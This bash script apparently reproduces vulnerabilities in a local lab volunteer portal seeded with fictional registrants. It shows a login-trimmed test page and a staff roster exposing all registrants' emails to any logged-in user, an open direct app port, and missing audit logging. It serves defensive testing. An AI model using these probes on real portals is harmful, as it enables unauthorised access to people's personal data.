#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-22480}"
DIRECT_PORT="${LAB_DIRECT_PORT:-22481}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-volunteer-portal-lab"
LOGIN_PATH="/portal/member/login"
REGISTRANT_EMAILS="taro.yamada@example.invalid hanako.sato@example.invalid ichiro.suzuki@example.invalid misaki.takahashi@example.invalid kenta.tanaka@example.invalid aya.ito@example.invalid"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() {
  echo "FAIL: $*" >&2
  exit 1
}

# 本文に架空の登録者6名全員のメールアドレスが含まれるか
has_all_emails() {
  local file="$1" e
  for e in $REGISTRANT_EMAILS; do
    grep -qF "$e" "$file" || return 1
  done
  return 0
}

# ゲートウェイ経由でログインし、セッションの値だけを出力する
login() {
  local hdr="$TMP_DIR/login_${RANDOM}.hdr" code
  code="$(curl -s -o /dev/null -D "$hdr" -w '%{http_code}' -m 5 \
    --data-urlencode "email=$1" --data-urlencode "password=$2" "${BASE_URL}${LOGIN_PATH}")"
  [[ "$code" == "303" ]] || fail "login for $1 expected 303, got ${code}"
  python3 - "$hdr" <<'PY'
import pathlib, re, sys
for line in pathlib.Path(sys.argv[1]).read_text(encoding="latin-1").splitlines():
    if line.lower().startswith("set-cookie:"):
        m = re.match(r"\s*lab_session=([^;\s]+)", line.split(":", 1)[1])
        if m:
            print(m.group(1))
            sys.exit(0)
sys.exit("FAIL: lab_session cookie was not set")
PY
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys, json
d = json.load(sys.stdin)
sys.exit(0 if d.get("service") == "jusnity-volunteer-portal-lab" and d.get("registrants_seeded") == 6 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL}" >&2
  exit 1
fi
[[ -n "$(docker compose ps -q db)" ]] || fail "db container of this compose project is not running"
pre_logs="$(docker compose exec -T db psql -U postgres -d lab_portal -v ON_ERROR_STOP=1 -t -A -c "SELECT count(*) FROM access_audit_logs;")"
[[ "$pre_logs" =~ ^[0-9]+$ ]] || fail "could not read audit baseline (got '${pre_logs}')"

echo "=== [1] Leftover test page: reachable by trimming the login URL, while logged in ==="
code="$(curl -s -o "$TMP_DIR/login_page.html" -w '%{http_code}' -m 5 "${BASE_URL}${LOGIN_PATH}")"
[[ "$code" == "200" ]] || fail "login page ${LOGIN_PATH} expected 200, got ${code}"
trimmed_path="${LOGIN_PATH%login}"
echo "login URL: ${LOGIN_PATH}  ->  trimmed URL: ${trimmed_path}"

code="$(curl -s -o "$TMP_DIR/devcheck_anon.html" -w '%{http_code}' -m 5 "${BASE_URL}${trimmed_path}")"
[[ "$code" == "401" ]] || fail "expected the trimmed URL to require login (401) when not logged in, got ${code}"
if grep -qF "@example.invalid" "$TMP_DIR/devcheck_anon.html"; then
  fail "registrant data leaked without login (unexpected for this lab design)"
fi

yamada_tok="$(login "taro.yamada@example.invalid" "demo-pass-yamada")"
code="$(curl -s -o "$TMP_DIR/devcheck_yamada.html" -w '%{http_code}' -m 5 -H "Cookie: lab_session=${yamada_tok}" "${BASE_URL}${trimmed_path}")"
[[ "$code" == "200" ]] || fail "expected logged-in registrant to open ${trimmed_path} (200), got ${code}"
grep -qF "動作確認用ページ" "$TMP_DIR/devcheck_yamada.html" || fail "test page marker not found at ${trimmed_path}"
has_all_emails "$TMP_DIR/devcheck_yamada.html" || fail "expected all 6 registrant emails on the leftover test page"
echo "REPRODUCED [1]: registrant 101 opened ${trimmed_path} and saw all 6 registrants' email addresses (anonymous got 401)."

echo "=== [2] Gateway forwards every path & direct app port is open ==="
code="$(curl -s -D "$TMP_DIR/oa.hdr" -o /dev/null -w '%{http_code}' -m 5 "${BASE_URL}/openapi.json")"
[[ "$code" == "200" ]] || fail "expected unlisted path /openapi.json to be forwarded (200), got ${code}"
grep -qi '^x-lab-upstream: portal-api' "$TMP_DIR/oa.hdr" || fail "expected /openapi.json response to come from the app"
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" 2>/dev/null || true)"
if ! printf '%s' "$direct_resp" | python3 -c 'import sys, json; d = json.load(sys.stdin); sys.exit(0 if d.get("service") == "jusnity-volunteer-portal-lab" else 1)' 2>/dev/null; then
  fail "expected direct app port ${DIRECT_PORT} to serve ${SERVICE_ID}"
fi
echo "REPRODUCED [2]: gateway forwarded /openapi.json to the app, and direct port ${DIRECT_PORT} served the app."

echo "=== [3] Login-only check: a registrant opens the staff roster ==="
code="$(curl -s -o "$TMP_DIR/roster_yamada.html" -w '%{http_code}' -m 5 -H "Cookie: lab_session=${yamada_tok}" "${BASE_URL}/portal/staff/registrants")"
[[ "$code" == "200" ]] || fail "expected registrant to open staff roster on vulnerable main (200), got ${code}"
has_all_emails "$TMP_DIR/roster_yamada.html" || fail "expected all 6 registrant emails on the staff roster"
echo "REPRODUCED [3]: registrant 101 (role=registrant) opened /portal/staff/registrants and saw all 6 registrants."

echo "=== [4] No access record for pages that show personal data ==="
post_logs="$(docker compose exec -T db psql -U postgres -d lab_portal -v ON_ERROR_STOP=1 -t -A -c "SELECT count(*) FROM access_audit_logs;")"
[[ "$post_logs" =~ ^[0-9]+$ ]] || fail "could not read audit count (got '${post_logs}')"
if [[ "$post_logs" != "$pre_logs" ]]; then
  fail "expected 0 new audit rows on vulnerable main (pre=${pre_logs}, post=${post_logs})"
fi
echo "REPRODUCED [4]: personal-data pages were opened but access_audit_logs gained 0 rows."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
